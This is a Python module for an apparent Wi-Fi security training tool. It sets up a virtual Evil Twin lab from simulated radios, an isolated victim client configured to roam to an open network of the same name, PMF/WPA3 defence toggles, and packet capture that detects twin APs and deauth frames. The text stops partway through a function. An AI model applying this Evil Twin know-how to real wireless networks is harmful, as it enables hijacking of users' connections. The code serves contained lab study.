"""Evil Twin virtual wireless lab (mac80211_hwsim + isolated victim netns) and CLI dashboard sync.

Provides:
- EvilVirtualLab: creates 4 mac80211_hwsim radios (normal_ap, fake_ap, radio, victim),
  isolates the victim PHY inside a dedicated network namespace (wfsat-et-victim), and runs
  wpa_supplicant + DHCP + gateway/external ping so real 802.11 Auth/Assoc/EAPOL/Data/DHCP
  frames are generated without physical Wi-Fi adapters or an external phone.
- EvilCliMonitor: runs the virtual lab directly from the console while streaming live
  TShark packet evidence to <WFSAT_LOG_DIR>/scenarios/evil-twin/evil_live.json so the
  WFSAT web dashboard stays in sync in real time.

Usage (Linux, root):
  Terminal 1 (lab + normal AP + virtual victim + dashboard sync):
    sudo python3 -m practice.evil_lab
    sudo python3 -m practice.evil_lab --pmf 2 --block-open   # PMF 필수 + Open 로밍 차단
    sudo python3 -m practice.evil_lab --wpa3 --block-open    # WPA3-SAE + Open 로밍 차단
  Terminal 2 (Evil Twin attack: fake OPEN AP + Deauth, Ctrl+C stops attack only):
    sudo python3 -m practice.evil_lab --attack
  Inspect / cleanup:
    sudo python3 -m practice.evil_lab --status
    sudo python3 -m practice.evil_lab --cleanup
"""
import argparse
import json
import os
from pathlib import Path
import queue
import re
import shlex
import shutil
import signal
import subprocess
import sys
import threading
import time

from practice.packets import Evidence, FIELDS, REQUIRED, decode

ROOT = Path(__file__).resolve().parents[1]
DEFAULT_VICTIM_NS = "wfsat-et-victim"
DEFAULT_ESSID = "test_lab"
DEFAULT_PASS = "labpass123"
DEFAULT_CHANNEL = 6
CHANNEL_FREQS = {ch: 2412 + (ch - 1) * 5 for ch in range(1, 12)}


def now_ms():
    return int(time.time() * 1000)


def _log_root():
    return Path(os.environ.get("WFSAT_LOG_DIR", "/tmp/et_logs"))


def _live_json_path():
    return _log_root() / "scenarios" / "evil-twin" / "evil_live.json"


def _lab_state_path():
    return _log_root() / "scenarios" / "evil-twin" / "lab_state.json"


def _run(argv, *, check=True):
    proc = subprocess.run(
        [str(a) for a in argv],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )
    if check and proc.returncode != 0:
        detail = (proc.stderr or proc.stdout).strip()
        raise RuntimeError(f"{' '.join(str(a) for a in argv)} 실패: {detail}")
    return proc


def _stop_proc(proc, timeout=5):
    if proc is None or proc.poll() is not None:
        return
    try:
        os.killpg(proc.pid, signal.SIGTERM)
        proc.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        try:
            os.killpg(proc.pid, signal.SIGKILL)
            proc.wait(timeout=2)
        except OSError:
            pass
    except ProcessLookupError:
        pass


def _existing_namespaces():
    proc = _run(["ip", "netns", "list"], check=False)
    if proc.returncode != 0:
        return set()
    return {line.split()[0] for line in proc.stdout.splitlines() if line.strip()}


def _is_hwsim_iface(name):
    base = Path("/sys/class/net") / name
    try:
        dev_path = (base / "device").resolve().as_posix()
        if "mac80211_hwsim" in dev_path:
            return True
        driver_link = base / "device" / "driver"
        if driver_link.exists() and driver_link.resolve().name == "mac80211_hwsim":
            return True
    except OSError:
        pass
    return False


def list_hwsim_radios():
    """Return idle mac80211_hwsim wireless interfaces in the root namespace."""
    proc = _run(["iw", "dev"], check=False)
    if proc.returncode != 0:
        return []
    phy, current, items = "", None, []
    for raw in proc.stdout.splitlines():
        line = raw.strip()
        if line.startswith("phy#"):
            phy = "phy" + line[4:]
        elif line.startswith("Interface "):
            current = {"name": line.split()[1], "phy": phy}
            items.append(current)
        elif current is not None and line.startswith("type "):
            current["mode"] = line.split()[1]
    counts = {}
    for item in items:
        counts[item["phy"]] = counts.get(item["phy"], 0) + 1
    radios = []
    for item in items:
        name = item["name"]
        if counts.get(item["phy"], 0) != 1 or not _is_hwsim_iface(name):
            continue
        base = Path("/sys/class/net") / name
        try:
            mac = (base / "address").read_text().strip().lower()
            dev_path = (base / "device").resolve().as_posix()
            ifindex = int((base / "ifindex").read_text().strip())
        except (OSError, ValueError):
            continue
        link_proc = _run(["ip", "-j", "addr", "show", "dev", name], check=False)
        addrs = []
        if link_proc.returncode == 0 and link_proc.stdout.strip():
            try:
                addrs = json.loads(link_proc.stdout)[0].get("addr_info", [])
            except (ValueError, IndexError, KeyError):
                addrs = []
        if any(a.get("scope") == "global" for a in addrs):
            continue
        radios.append({
            "name": name,
            "phy": item["phy"],
            "mac": mac,
            "path": dev_path,
            "ifindex": ifindex,
            "mode": item.get("mode", "managed"),
        })
    radios.sort(key=lambda r: [int(p) if p.isdigit() else p for p in re.split(r"(\d+)", r["name"])])
    return radios


def hwsim_available():
    """Return True if mac80211_hwsim is already loaded or loadable via modprobe."""
    if Path("/sys/module/mac80211_hwsim").exists():
        return True
    if not shutil.which("modprobe"):
        return False
    if shutil.which("modinfo"):
        return _run(["modinfo", "mac80211_hwsim"], check=False).returncode == 0
    return True


def _move_phy_to_netns(phy, netns):
    """Move a wireless phy into a named network namespace (supports old & new iw)."""
    res = _run(["iw", "phy", phy, "set", "netns", "name", netns], check=False)
    if res.returncode == 0:
        return
    holder = subprocess.Popen(
        ["ip", "netns", "exec", netns, "sleep", "30"],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        time.sleep(0.15)
        _run(["iw", "phy", phy, "set", "netns", str(holder.pid)])
    finally:
        holder.terminate()
        try:
            holder.wait(timeout=2)
        except subprocess.TimeoutExpired:
            holder.kill()


def _detect_ns_wifi_iface(netns):
    """Find the wireless interface name and MAC inside a network namespace."""
    proc = _run(["ip", "netns", "exec", netns, "iw", "dev"])
    iface = None
    for raw in proc.stdout.splitlines():
        line = raw.strip()
        if line.startswith("Interface "):
            iface = line.split()[1]
            break
    if not iface:
        raise RuntimeError(f"네임스페이스 {netns} 안에서 무선 인터페이스를 찾지 못했습니다.")
    link_proc = _run(["ip", "netns", "exec", netns, "ip", "-j", "link", "show", "dev", iface])
    mac = ""
    try:
        mac = json.loads(link_proc.stdout)[0].get("address", "").lower()
    except (ValueError, IndexError, KeyError):
        pass
    return iface, mac


def _normalize_ssid(ssid):
    return re.sub("[\u200b\u200c\u200d\u2060\ufeff]", "", ssid or "")


class EvilVirtualLab:
    """Manages 4 mac80211_hwsim radios + an isolated virtual victim client."""

    def __init__(self, *, victim_ns=DEFAULT_VICTIM_NS, channel=DEFAULT_CHANNEL,
                 essid=DEFAULT_ESSID, passphrase=DEFAULT_PASS, allow_open_roam=True,
                 pmf_mode=0, wpa3_mode="0"):
        self.victim_ns = victim_ns
        self.channel = int(channel)
        self.essid = essid
        self.passphrase = passphrase
        self.allow_open_roam = bool(allow_open_roam)
        self.pmf_mode = int(pmf_mode) if int(pmf_mode) in (0, 1, 2) else 0
        self.wpa3_mode = str(wpa3_mode) if str(wpa3_mode) in ("0", "1", "transition") else "0"
        self.loaded_hwsim = False
        self.created_ns = False
        self.roles = {}  # normal_ap, fake_ap, radio, victim
        self.victim_iface = ""
        self.victim_mac = ""
        self.victim_phy = ""
        self._workdir = None
        self._wpa_proc = None
        self._ping_proc = None
        self._stop_event = threading.Event()
        self._watcher_thread = None
        self._nm_detached = []

    def create(self):
        if not hasattr(os, "geteuid") or os.geteuid() != 0:
            raise RuntimeError("가상 Evil Twin 실습은 root 권한이 필요합니다.")
        for binary in ("iw", "ip", "modprobe"):
            if not shutil.which(binary):
                raise RuntimeError(f"필수 도구 누락: {binary}")

        # Clean any stale victim namespace before checking available hwsim radios.
        if self.victim_ns in _existing_namespaces():
            _run(["ip", "netns", "del", self.victim_ns], check=False)
            time.sleep(0.3)

        radios = list_hwsim_radios()
        if len(radios) < 4:
            if not Path("/sys/module/mac80211_hwsim").exists():
                _run(["modprobe", "mac80211_hwsim", "radios=4"])
                self.loaded_hwsim = True
                time.sleep(0.6)
                radios = list_hwsim_radios()
            else:
                # Reload only if no hwsim radios are currently in use.
                rm = _run(["modprobe", "-r", "mac80211_hwsim"], check=False)
                if rm.returncode == 0:
                    _run(["modprobe", "mac80211_hwsim", "radios=4"])
                    self.loaded_hwsim = True
                    time.sleep(0.6)
                    radios = list_hwsim_radios()
        if len(radios) < 4:
            raise RuntimeError(
                f"mac80211_hwsim 가상 무선 라디오 4개가 필요합니다 (현재 사용 가능 {len(radios)}개). "
                "기존 hwsim 사용 프로세스를 종료한 뒤 'sudo modprobe -r mac80211_hwsim && sudo modprobe mac80211_hwsim radios=4'로 초기화하세요."
            )

        normal, fake, radio, victim = radios[:4]
        self.roles = {
            "normal_ap": normal,
            "fake_ap": fake,
            "radio": radio,
            "victim": victim,
        }
        self.victim_phy = victim["phy"]

        # Detach all 4 virtual radios from NetworkManager so NM won't interfere.
        if shutil.which("nmcli"):
            for r in (normal, fake, radio, victim):
                res = _run(["nmcli", "dev", "set", r["name"], "managed", "no"], check=False)
                if res.returncode == 0:
                    self._nm_detached.append(r["name"])

        # Isolate victim PHY in its own network namespace so DHCP/routes never collide with host APs.
        _run(["ip", "netns", "add", self.victim_ns])
        self.created_ns = True
        _run(["ip", "netns", "exec", self.victim_ns, "ip", "link", "set", "lo", "up"])
        _move_phy_to_netns(self.victim_phy, self.victim_ns)
        time.sleep(0.3)
        self.victim_iface, self.victim_mac = _detect_ns_wifi_iface(self.victim_ns)
        _run(["ip", "netns", "exec", self.victim_ns, "ip", "link", "set", self.victim_iface, "up"])
        self.roles["victim"] = {
            **victim,
            "name": self.victim_iface,
            "mac": self.victim_mac or victim["mac"],
            "netns": self.victim_ns,
        }
        return self.roles

    def victim_role_dict(self, slot=4):
        v = self.roles.get("victim")
        if not v:
            return None
        return {
            "slot": slot,
            "role": "victim (가상 단말)",
            "name": v["name"],
            "phy": v["phy"],
            "path": f"netns:{self.victim_ns}",
            "mac": v["mac"],
        }

    def effective_pmf(self):
        return 2 if self.wpa3_mode == "1" else self.pmf_mode

    def defense_state(self):
        eff_pmf = self.effective_pmf()
        return {
            "pmf_mode": eff_pmf,
            "pmf_required": eff_pmf == 2,
            "wpa3_enabled": self.wpa3_mode == "1",
            "wpa3_mode": self.wpa3_mode,
            "allow_open_roam": self.allow_open_roam,
            "open_roam_blocked": not self.allow_open_roam,
        }

    def build_victim_wpa_conf(self, ctrl_dir):
        """Generate wpa_supplicant.conf matching active PMF/WPA3/Open-roam defense policy."""
        freq = CHANNEL_FREQS.get(self.channel, 2437)
        if self.wpa3_mode == "1":
            key_mgmt = "SAE"
            pmf_line = "    ieee80211w=2"
        elif self.wpa3_mode == "transition":
            key_mgmt = "SAE WPA-PSK-SHA256 WPA-PSK"
            pmf_line = f"    ieee80211w={2 if self.pmf_mode == 2 else 1}"
        elif self.pmf_mode == 2:
            key_mgmt = "WPA-PSK-SHA256"
            pmf_line = "    ieee80211w=2"
        elif self.pmf_mode == 1:
            key_mgmt = "WPA-PSK-SHA256 WPA-PSK"
            pmf_line = "    ieee80211w=1"
        else:
            key_mgmt = "WPA-PSK"
            pmf_line = None

        conf_lines = [
            f"ctrl_interface={ctrl_dir}",
            "update_config=0",
            f"freq_list={freq}",
            "",
            "network={",
            f'    ssid="{self.essid}"',
            f'    psk="{self.passphrase}"',
            f"    key_mgmt={key_mgmt}",
        ]
        if pmf_line:
            conf_lines.append(pmf_line)
        conf_lines.extend([
            "    priority=2",
            "}",
        ])
        if self.allow_open_roam:
            conf_lines.extend([
                "",
                "network={",
                f'    ssid="{self.essid}"',
                "    key_mgmt=NONE",
                "    priority=1",
                "}",
            ])
        return "\n".join(conf_lines) + "\n"

    def start_victim(self, workdir):
        """Start wpa_supplicant + DHCP/ping watcher inside the isolated victim namespace."""
        if not shutil.which("wpa_supplicant"):
            raise RuntimeError("가상 피해자 단말 실행에 wpa_supplicant가 필요합니다. (sudo apt install -y wpasupplicant)")
        self._workdir = Path(workdir)
        self._workdir.mkdir(parents=True, exist_ok=True)
        ctrl_dir = self._workdir / "wpa_ctrl"
        ctrl_dir.mkdir(parents=True, exist_ok=True)

        conf_path = self._workdir / "victim_wpa.conf"
        conf_path.write_text(self.build_victim_wpa_conf(ctrl_dir), encoding="utf-8")
        conf_path.chmod(0o600)

        log_path = self._workdir / "victim-wpa.log"
        log_fh = log_path.open("ab")
        try:
            self._wpa_proc = subprocess.Popen(
                [
                    "ip", "netns", "exec", self.victim_ns,
                    "wpa_supplicant", "-D", "nl80211",
                    "-i", self.victim_iface, "-c", str(conf_path),
                ],
                stdin=subprocess.DEVNULL,
                stdout=log_fh,
                stderr=log_fh,
                start_new_session=True,
            )
        finally:
            log_fh.close()

        self._stop_event.clear()
        self._watcher_thread = threading.Thread(target=self._victim_loop, daemon=True)
        self._watcher_thread.start()

    def reconfigure_victim(self, *, allow_open_roam=None, pmf_mode=None, wpa3_mode=None):
        """Apply updated PMF/WPA3/Open-roam policy to the virtual victim client immediately."""
        if allow_open_roam is not None:
            self.allow_open_roam = bool(allow_open_roam)
        if pmf_mode is not None:
            self.pmf_mode = int(pmf_mode) if int(pmf_mode) in (0, 1, 2) else 0
        if wpa3_mode is not None:
            self.wpa3_mode = str(wpa3_mode) if str(wpa3_mode) in ("0", "1", "transition") else "0"
        if not self._workdir or not self.victim_iface:
            return False, "가상 피해자 단말이 아직 시작되지 않았습니다."
        self.stop_victim()
        if self.victim_ns in _existing_namespaces():
            _run(["ip", "netns", "exec", self.victim_ns, "ip", "addr", "flush", "dev", self.victim_iface], check=False)
        self.start_victim(self._workdir)
        st = self.defense_state()
        sec = "WPA3-SAE(PMF 필수)" if st["wpa3_enabled"] else ("WPA2-PSK-SHA256(PMF 필수)" if st["pmf_required"] else "WPA2-PSK")
        roam = "Open 로밍 차단" if st["open_roam_blocked"] else "Open 로밍 허용"
        return True, f"가상 단말 재설정 완료 · {sec} · {roam}"

    def _current_victim_bssid(self):
        proc = _run(["ip", "netns", "exec", self.victim_ns, "iw", "dev", self.victim_iface, "link"], check=False)
        if proc.returncode != 0:
            return None
        match = re.search(r"Connected to ([0-9a-fA-F:]{17})", proc.stdout)
        return match.group(1).lower() if match else None

    def _write_dhcp_hook_script(self):
        """Write a minimal DHCP script that configures IP/route only and never touches host /etc/resolv.conf."""
        script = self._workdir / "victim-dhcp-hook.sh"
        script.write_text(
            "#!/bin/sh\n"
            "case \"${reason:-$1}\" in\n"
            "  PREINIT|deconfig)\n"
            "    ip link set \"$interface\" up 2>/dev/null || true\n"
            "    ;;\n"
            "  BOUND|RENEW|REBIND|REBOOT|bound|renew)\n"
            "    ip_addr=\"${new_ip_address:-$ip}\"\n"
            "    netmask=\"${new_subnet_mask:-${subnet:-255.255.255.0}}\"\n"
            "    routers=\"${new_routers:-$router}\"\n"
            "    ip addr flush dev \"$interface\" 2>/dev/null || true\n"
            "    if [ -n \"$ip_addr\" ]; then\n"
            "      ip addr add \"$ip_addr/$netmask\" dev \"$interface\" 2>/dev/null || true\n"
            "    fi\n"
            "    if [ -n \"$routers\" ]; then\n"
            "      gw=\"${routers%% *}\"\n"
            "      ip route replace default via \"$gw\" dev \"$interface\" 2>/dev/null || true\n"
            "    fi\n"
            "    ;;\n"
            "esac\n"
            "exit 0\n",
            encoding="utf-8",
        )
        script.chmod(0o755)
        return script

    def _obtain_dhcp_and_gateway(self):
        """Acquire a DHCP lease inside victim_ns without modifying host /etc/resolv.conf."""
        _run(["ip", "netns", "exec", self.victim_ns, "ip", "addr", "flush", "dev", self.victim_iface], check=False)
        hook_script = self._write_dhcp_hook_script()
        if shutil.which("dhclient"):
            pidfile = self._workdir / "dhclient.pid"
            leasefile = self._workdir / "dhclient.leases"
            _run([
                "ip", "netns", "exec", self.victim_ns,
                "dhclient", "-1", "-4", "-pf", str(pidfile), "-lf", str(leasefile),
                "-sf", str(hook_script), self.victim_iface,
            ], check=False)
        elif shutil.which("udhcpc"):
            _run([
                "ip", "netns", "exec", self.victim_ns,
                "udhcpc", "-n", "-q", "-t", "5", "-s", str(hook_script), "-i", self.victim_iface,
            ], check=False)
        elif shutil.which("dhcpcd"):
            _run([
                "ip", "netns", "exec", self.victim_ns,
                "dhcpcd", "-4", "-1", "--nohook", "resolv.conf,hostname,ntp.conf,lookup-hostname",
                self.victim_iface,
            ], check=False)
        route = _run(["ip", "netns", "exec", self.victim_ns, "ip", "-j", "route", "show", "default"], check=False)
        if route.returncode == 0 and route.stdout.strip():
            try:
                rows = json.loads(route.stdout)
                if rows and rows[0].get("gateway"):
                    return rows[0]["gateway"]
            except (ValueError, IndexError, KeyError):
                pass
        return None

    def _restart_ping(self, target_ip):
        _stop_proc(self._ping_proc, timeout=2)
        self._ping_proc = None
        if not target_ip or not shutil.which("ping"):
            return
        self._ping_proc = subprocess.Popen(
            ["ip", "netns", "exec", self.victim_ns, "ping", "-i", "1.5", "-W", "1", target_ip],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )

    def _victim_loop(self):
        last_bssid = None
        last_scan_nudge = 0.0
        ctrl_dir = (self._workdir / "wpa_ctrl") if self._workdir else None
        has_wpa_cli = bool(shutil.which("wpa_cli"))
        while not self._stop_event.is_set():
            bssid = self._current_victim_bssid()
            if bssid and bssid != last_bssid:
                last_bssid = bssid
                gw = self._obtain_dhcp_and_gateway()
                if gw and not self._stop_event.is_set():
                    self._restart_ping(gw)
            elif not bssid:
                if last_bssid is not None:
                    last_bssid = None
                    _stop_proc(self._ping_proc, timeout=2)
                    self._ping_proc = None
                now_m = time.monotonic()
                if has_wpa_cli and ctrl_dir and ctrl_dir.is_dir() and (now_m - last_scan_nudge) >= 4.0:
                    last_scan_nudge = now_m
                    _run(["ip", "netns", "exec", self.victim_ns, "wpa_cli", "-p", str(ctrl_dir), "-i", self.victim_iface, "scan"], check=False)
            self._stop_event.wait(1.5)

    def stop_victim(self):
        self._stop_event.set()
        if self._watcher_thread and self._watcher_thread.is_alive():
            self._watcher_thread.join(timeout=3)
        _stop_proc(self._ping_proc, timeout=2)
        self._ping_proc = None
        _stop_proc(self._wpa_proc, timeout=4)
        self._wpa_proc = None

    def close(self):
        errors = []
        self.stop_victim()
        if self.created_ns and self.victim_ns in _existing_namespaces():
            res = _run(["ip", "netns", "del", self.victim_ns], check=False)
            if res.returncode != 0:
                errors.append(f"가상 단말 네임스페이스 정리 실패 ({self.victim_ns}): {res.stderr.strip()}")
            else:
                time.sleep(0.3)
        self.created_ns = False
        if self.loaded_hwsim and Path("/sys/module/mac80211_hwsim").exists():
            res = _run(["modprobe", "-r", "mac80211_hwsim"], check=False)
            if res.returncode != 0:
                errors.append(f"mac80211_hwsim 언로드 실패: {res.stderr.strip()}")
        self.loaded_hwsim = False
        return errors


class EvilCliMonitor:
    """Console Evil Twin virtual lab runner with live Dashboard JSON sync."""

    def __init__(self, *, channel=DEFAULT_CHANNEL, essid=DEFAULT_ESSID, passphrase=DEFAULT_PASS,
                 start_normal_ap=True, start_victim=True, enable_nat=True, allow_open_roam=True,
                 pmf_mode=0, wpa3_mode="0"):
        self.channel = int(channel)
        self.essid = essid
        self.passphrase = passphrase
        self.start_normal_ap = start_normal_ap
        self.start_victim = start_victim
        self.enable_nat = enable_nat
        self.allow_open_roam = bool(allow_open_roam)
        self.pmf_mode = int(pmf_mode) if int(pmf_mode) in (0, 1, 2) else 0
        self.wpa3_mode = str(wpa3_mode) if str(wpa3_mode) in ("0", "1", "transition") else "0"

        self.session_id = f"cli_evil_{int(time.time())}"
        self.output = _log_root() / "practice" / self.session_id
        self.live_path = _live_json_path()
        self.state_path = _lab_state_path()
        self.lab = EvilVirtualLab(
            channel=self.channel,
            essid=self.essid,
            passphrase=self.passphrase,
            allow_open_roam=self.allow_open_roam,
            pmf_mode=self.pmf_mode,
            wpa3_mode=self.wpa3_mode,
        )
        self.evidence = Evidence(started=now_ms())
        self.evidence.set_defense(**self.lab.defense_state())
        self.fields = list(FIELDS)
        self.uplink = ""
        self.nat_active = False
        self.packet_queue = queue.Queue(maxsize=12000)
        self.processes = {}
        self.readers = []
        self.commands = []
        self.capture_started = {}
        self.ready = {}
        self.files = []
        self.warnings = []
        self.errors = []
        self.stopping = False

    def _default_uplink(self):
        proc = _run(["ip", "-j", "route", "show", "default"], check=False)
        if proc.returncode != 0 or not proc.stdout.strip():
            return ""
        try:
            for row in json.loads(proc.stdout):
                if row.get("dev"):
                    return row["dev"]
        except ValueError:
            pass
        return ""

    def _prepare_radio_monitor(self, iface):
        _run(["ip", "link", "set", iface, "down"])
        _run(["iw", "dev", iface, "set", "type", "monitor"])
        _run(["ip", "link", "set", iface, "up"])
        _run(["iw", "dev", iface, "set", "channel", str(self.channel)])

    def _prepare_managed(self, iface):
        _run(["ip", "link", "set", iface, "down"])
        _run(["iw", "dev", iface, "set", "type", "managed"])
        _run(["ip", "link", "set", iface, "up"])

    def _read_capture(self, proc, source, filename):
        try:
            for line in iter(proc.stdout.readline, b""):
                pkt = decode(self.fields, line.decode("utf-8", "replace"), source, filename)
                if pkt:
                    try:
                        self.packet_queue.put_nowait(pkt)
                    except queue.Full:
                        pass
        finally:
            try:
                proc.stdout.close()
            except OSError:
                pass

    def start_capture(self, source, iface):
        if source in self.capture_started:
            return
        filename = f"{source}.pcapng"
        pcap = self.output / "private" / filename
        argv = [
            "tshark", "-n", "-l", "-i", iface,
            "-w", str(pcap), "-P", "-T", "fields",
            "-E", "separator=/t", "-E", "occurrence=f",
        ]
        for field in self.fields:
            argv.extend(["-e", field])
        log_fh = (self.output / "private" / f"capture-{source}.log").open("ab")
        try:
            proc = subprocess.Popen(
                argv, cwd=ROOT, stdin=subprocess.DEVNULL,
                stdout=subprocess.PIPE, stderr=log_fh, start_new_session=True,
            )
        finally:
            log_fh.close()
        self.processes[f"capture-{source}"] = proc
        self.commands.append({"name": f"capture-{source}", "time": now_ms(), "command": shlex.join(argv)})
        self.capture_started[source] = now_ms()
        self.files.append(filename)
        reader = threading.Thread(target=self._read_capture, args=(proc, source, filename), daemon=True)
        self.readers.append(reader)
        reader.start()

    def _read_ap(self, proc, role):
        log_path = self.output / "private" / f"{role}.log"
        with log_path.open("ab") as logfile:
            for line in iter(proc.stdout.readline, b""):
                logfile.write(line)
                logfile.flush()
                values = line.decode("utf-8", "replace").rstrip().split("\t")
                if len(values) >= 6 and values[:2] == ["WFSAT-AP", "ready"]:
                    self.ready[role] = values[3].lower()
                    if role == "normal_ap":
                        self.evidence.normal = values[3].lower()
        try:
            proc.stdout.close()
        except OSError:
            pass

    def _launch_normal_ap(self):
        iface = self.lab.roles["normal_ap"]["name"]
        env = dict(
            os.environ,
            LAB_IFACE=iface,
            LAB_CHANNEL=str(self.channel),
            LAB_UPLINK=self.uplink,
            LAB_NAT="1" if self.nat_active else "0",
            LAB_WORKDIR=str(self.output / "private" / "normal_ap"),
            LAB_LOCK_FILE=f"/run/lock/wfsat-ap-{iface}.lock",
            LAB_ESSID=self.essid,
            LAB_PASS=self.passphrase,
            LAB_OPEN="0",
            LAB_PMF=str(self.lab.effective_pmf()),
            LAB_WPA3=str(self.lab.wpa3_mode),
            LAB_AP_IP="192.168.50.1",
            LAB_NET="192.168.50.0",
            LAB_DHCP_START="192.168.50.50",
            LAB_DHCP_END="192.168.50.150",
            LAB_WRITE_CONFIG="0",
        )
        argv = ["bash", "evil_twin/lab_victim_ap.sh", "--session", iface]
        log_fh = (self.output / "private" / "normal_ap.log").open("ab")
        try:
            proc = subprocess.Popen(
                argv, cwd=ROOT, env=env, stdin=subprocess.DEVNULL,
                stdout=subprocess.PIPE, stderr=log_fh, start_new_session=True,
            )
        finally:
            log_fh.close()
        self.processes["normal_ap"] = proc
        self.commands.append({"name": "normal_ap", "time": now_ms(), "command": shlex.join(argv)})
        reader = threading.Thread(target=self._read_ap, args=(proc, "normal_ap"), daemon=True)
        self.readers.append(reader)
        reader.start()

    def _iface_has_ipv4(self, iface):
        proc = _run(["ip", "-j", "-4", "addr", "show", "dev", iface], check=False)
        if proc.returncode != 0 or not proc.stdout.strip():
            return False
        try:
            info = json.loads(proc.stdout)
            return bool(info and info[0].get("addr_info"))
        except (ValueError, IndexError, KeyError):
            return False

    def _write_lab_state(self):
        state = {
            "id": self.session_id,
            "pid": os.getpid(),
            "channel": self.channel,
            "essid": self.essid,
            "passphrase": self.passphrase,
            "uplink": self.uplink,
            "nat": self.nat_active,
            "defense": self.lab.defense_state(),
            "victim_ns": self.lab.victim_ns,
            "roles": {
                role: {
                    "name": info["name"],
                    "phy": info["phy"],
                    "mac": info["mac"],
                }
                for role, info in self.lab.roles.items()
            },
        }
        self.state_path.parent.mkdir(parents=True, exist_ok=True)
        tmp = self.state_path.with_suffix(".json.tmp")
        tmp.write_text(json.dumps(state, ensure_ascii=False, indent=2), encoding="utf-8")
        tmp.chmod(0o644)
        tmp.replace(self.state_path)

    def _describe_roles(self):
        out = []
        for idx, role in enumerate(("normal_ap", "fake_ap", "radio"), start=1):
            info = self.lab.roles.get(role)
            if info:
                out.append({
                    "slot": idx,
                    "role": role,
                    "name": info["name"],
                    "phy": info["phy"],
                    "path": info["path"],
                    "mac": info["mac"],
                })
        victim_desc = self.lab.victim_role_dict(slot=4)
        if victim_desc:
            out.append(victim_desc)
        return out

    def _infer_attack_state(self, snap):
        """Infer live Evil Twin attack phase purely from observed packets."""
        normal_bssid = self.evidence.normal
        aps = snap.get("aps") or []
        normal_ap = next((ap for ap in aps if ap["bssid"] == normal_bssid), None)
        norm_ssid = _normalize_ssid(normal_ap["ssid"]) if normal_ap else _normalize_ssid(self.essid)
        others = [
            ap for ap in aps
            if ap["bssid"] != normal_bssid and _normalize_ssid(ap.get("ssid")) == norm_ssid
        ]
        now = now_ms()
        recent_fake = any(now - ap.get("last", 0) < 12000 for ap in others)
        recent_deauth = any(
            f.get("type") == 0 and f.get("subtype") in (10, 12) and now - f.get("time", 0) < 12000
            for f in (snap.get("frames") or [])[-40:]
        )

        # Auto-mark attack_at as soon as a twin AP or deauth is observed after baseline.
        if self.evidence.baseline and not self.evidence.attack_at and (others or recent_deauth):
            self.evidence.attack_at = now

        # Auto-attach capture("fake") once fake_ap interface is up with an IPv4 address.
        fake_iface = self.lab.roles["fake_ap"]["name"]
        if "fake" not in self.capture_started and (others or self._iface_has_ipv4(fake_iface)):
            if self._iface_has_ipv4(fake_iface):
                self.start_capture("fake", fake_iface)

        if recent_fake or recent_deauth:
            return "running"
        if self.evidence.attack_at:
            return "stopped"
        return "idle"

    def publish(self, *, status="running", active=True, cleanup_complete=False):
        snap = self.evidence.snapshot()
        now = now_ms()
        attack_status = self._infer_attack_state(snap) if active else "stopped"
        capture_meta = {
            source: {
                "started": started,
                "status": "stopped" if not active else (
                    "receiving" if now - snap["sources"].get(source, {}).get("last", 0) < 10000 else "no-recent-packets"
                ),
                "count": snap["sources"].get(source, {}).get("count", 0),
            }
            for source, started in self.capture_started.items()
        }
        payload = {
            "id": self.session_id,
            "scenario": "evil-twin",
            "source": "cli",
            "virtual": True,
            "status": status,
            "active": active,
            "cleanup_complete": cleanup_complete,
            "pid": os.getpid(),
            "started": self.evidence.started,
            "updated": now,
            "uplink": self.uplink or None,
            "host_ready": dict(self.ready),
            "attack_status": attack_status,
            "roles": self._describe_roles(),
            "commands": self.commands[-30:],
            "capture": capture_meta,
            "files": list(self.files),
            "errors": list(self.errors[-20:]),
            "warnings": list(self.warnings[-40:]),
            "evidence": snap,
        }
        self.live_path.parent.mkdir(parents=True, exist_ok=True)
        tmp = self.live_path.with_suffix(".json.tmp")
        try:
            tmp.write_text(json.dumps(payload, ensure_ascii=False), encoding="utf-8")
            tmp.chmod(0o644)
            tmp.replace(self.live_path)
        except OSError:
            pass

    def drain_packets(self, journal=None):
        while True:
            try:
                pkt = self.packet_queue.get_nowait()
            except queue.Empty:
                break
            self.evidence.ingest(pkt)
            if journal is not None:
                journal.write(json.dumps(pkt, ensure_ascii=False) + "\n")

    def setup(self):
        for binary in ("iw", "ip", "tshark", "modprobe"):
            if not shutil.which(binary):
                raise RuntimeError(f"필수 도구 누락: {binary}")
        if self.start_normal_ap:
            for binary in ("hostapd", "dnsmasq"):
                if not shutil.which(binary):
                    raise RuntimeError(f"필수 도구 누락: {binary}")

        raw_fields = _run(["tshark", "-G", "fields"]).stdout
        available = {
            line.split("\t")[2]
            for line in raw_fields.splitlines()
            if line.startswith("F\t") and len(line.split("\t")) > 2
        }
        if not REQUIRED <= available:
            raise RuntimeError(f"TShark 필수 필드 미지원: {sorted(REQUIRED - available)}")
        self.fields = [f for f in FIELDS if f in available]

        self.output.mkdir(parents=True, exist_ok=True)
        (self.output / "private").mkdir(mode=0o700, exist_ok=True)

        self.uplink = os.environ.get("LAB_UPLINK") or self._default_uplink()
        self.nat_active = bool(self.enable_nat and self.uplink and shutil.which("iptables"))
        if self.enable_nat and not self.nat_active:
            self.warnings.append("기본 업링크 또는 iptables가 없어 NAT 없이(오프라인 가상 랩) 실행합니다.")

        self.lab.create()
        self._prepare_managed(self.lab.roles["normal_ap"]["name"])
        self._prepare_managed(self.lab.roles["fake_ap"]["name"])
        self._prepare_radio_monitor(self.lab.roles["radio"]["name"])

        self.evidence.normal = self.lab.roles["normal_ap"]["mac"]
        self.start_capture("radio", self.lab.roles["radio"]["name"])

        if self.start_normal_ap:
            self._launch_normal_ap()
        if self.start_victim:
            self.lab.start_victim(self.output / "private" / "victim")
            self.commands.append({
                "name": "virtual-victim",
                "time": now_ms(),
                "command": f"ip netns exec {self.lab.victim_ns} wpa_supplicant -i {self.lab.victim_iface} (auto DHCP + ping)",
            })

        self._write_lab_state()
        self.publish(status="running", active=True, cleanup_complete=False)

    def print_banner(self):
        r = self.lab.roles
        print("=" * 68)
        print("  WFSAT Evil Twin 가상 무선 실습망 (mac80211_hwsim) 실행 중")
        print("=" * 68)
        print(f"  세션 ID    : {self.session_id}")
        st = self.lab.defense_state()
